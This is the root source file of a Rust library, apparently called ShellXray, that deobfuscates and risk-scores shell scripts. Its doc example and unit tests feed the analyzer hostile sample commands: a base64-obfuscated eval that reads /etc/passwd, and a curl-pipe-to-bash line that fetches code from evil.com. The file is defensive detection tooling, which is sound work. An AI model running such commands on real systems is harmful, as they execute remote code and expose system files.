//! ShellXray — Deobfuscate and analyze shell/bash scripts for security.
//!
//! A library and CLI for detecting obfuscation techniques, unwrapping `eval`
//! layers, decoding payloads, extracting indicators of compromise, and scoring
//! risk in shell scripts.
//!
//! # Example
//! ```
//! use shellxray::analyze;
//! let report = analyze("eval $(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)");
//! assert!(!report.techniques.is_empty());
//! ```

pub mod beautifier;
pub mod decoder;
pub mod deobfuscator;
pub mod detector;
pub mod extractor;
pub mod model;
pub mod report;
pub mod risk;
pub mod tokenizer;

use model::AnalysisReport;

/// Run a full analysis on a shell script.
pub fn analyze(input: &str) -> AnalysisReport {
    let techniques = detector::detect(input);
    let iocs = extractor::extract(input);
    let deobfuscation = deobfuscator::deobfuscate(input);
    let beautified = beautifier::beautify(&deobfuscation.deobfuscated);
    let risk = risk::score(&techniques, &iocs, &deobfuscation, input);
    let line_count = input.lines().count();

    AnalysisReport {
        source: "<stdin>".to_string(),
        line_count,
        techniques,
        iocs,
        risk,
        deobfuscation,
        beautified,
    }
}

/// Run a full analysis with a named source.
pub fn analyze_named(input: &str, source: &str) -> AnalysisReport {
    let mut report = analyze(input);
    report.source = source.to_string();
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_analyze_clean() {
        let report = analyze("#!/bin/bash\necho hello world\nls -la\n");
        assert!(report.techniques.is_empty());
        assert_eq!(report.risk.score, 0);
    }

    #[test]
    fn test_analyze_obfuscated() {
        let report = analyze("eval $(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)");
        assert!(!report.techniques.is_empty());
        assert!(report.risk.score > 0);
        assert!(!report.deobfuscation.layers.is_empty());
    }

    #[test]
    fn test_analyze_curl_bash() {
        let report = analyze("curl -s http://evil.com/x.sh | bash");
        assert!(report
            .techniques
            .iter()
            .any(|t| { matches!(t, model::ObfuscationTechnique::CurlPipeBash) }));
        assert!(report.iocs.iter().any(|i| i.value.contains("evil.com")));
    }
}
